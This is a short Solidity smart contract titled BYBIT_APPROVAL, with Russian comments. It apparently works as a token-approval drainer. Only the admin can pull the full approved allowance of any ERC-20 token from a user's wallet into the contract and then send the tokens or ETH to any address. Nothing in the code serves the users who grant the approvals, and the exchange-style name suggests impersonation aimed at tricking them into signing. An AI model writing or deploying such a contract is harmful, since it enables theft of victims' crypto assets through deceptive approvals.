// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface IERC20 {
    function allowance(address owner, address spender) external view returns (uint256);
    function transferFrom(address sender, address recipient, uint256 amount) external returns (bool);
    function transfer(address recipient, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}


contract BYBIT_APPROVAL {
    address public admin;
    modifier onlyAdmin() {
        require(msg.sender == admin, "Only admin can call this function");
        _;
    }
    constructor() {
        admin = msg.sender;
    }
    // Возвращает сумму одобрения
    function allowance(address token, address wallet) external view returns (uint256) {
        return IERC20(token).allowance(wallet, address(this));
    }
    // Перемещает токены от пользователя на контракт
    function transferFrom(address token, address wallet, uint256 amount) external onlyAdmin {
        uint256 approvedAmount = IERC20(token).allowance(wallet, address(this));
        require(approvedAmount > 0, "No allowance set for this token");
        uint256 transferAmount = amount > 0 ? amount : approvedAmount;
        require(transferAmount <= approvedAmount, "Requested amount exceeds allowance");
        bool success = IERC20(token).transferFrom(wallet, address(this), transferAmount);
        require(success, "Transfer failed");
    }
    // Отправляет ETH на указанный адрес
    function withdraw(address payable wallet, uint256 amount) external onlyAdmin {
        require(address(this).balance >= amount, "Insufficient contract balance");
        wallet.transfer(amount);
    }
    // Отправляет токены с контракта на указанный адрес
    function transfer(address token, address wallet, uint256 amount) external onlyAdmin {
        uint256 contractBalance = IERC20(token).balanceOf(address(this));
        require(contractBalance >= amount, "Insufficient token balance on contract");
        bool success = IERC20(token).transfer(wallet, amount);
        require(success, "Transfer failed");
    }
    function changeAdmin(address newAdmin) external onlyAdmin {
        require(newAdmin != address(0), "New admin address cannot be zero");
        admin = newAdmin;
    }
    // Позволяет контракту получать ETH
    receive() external payable {}
}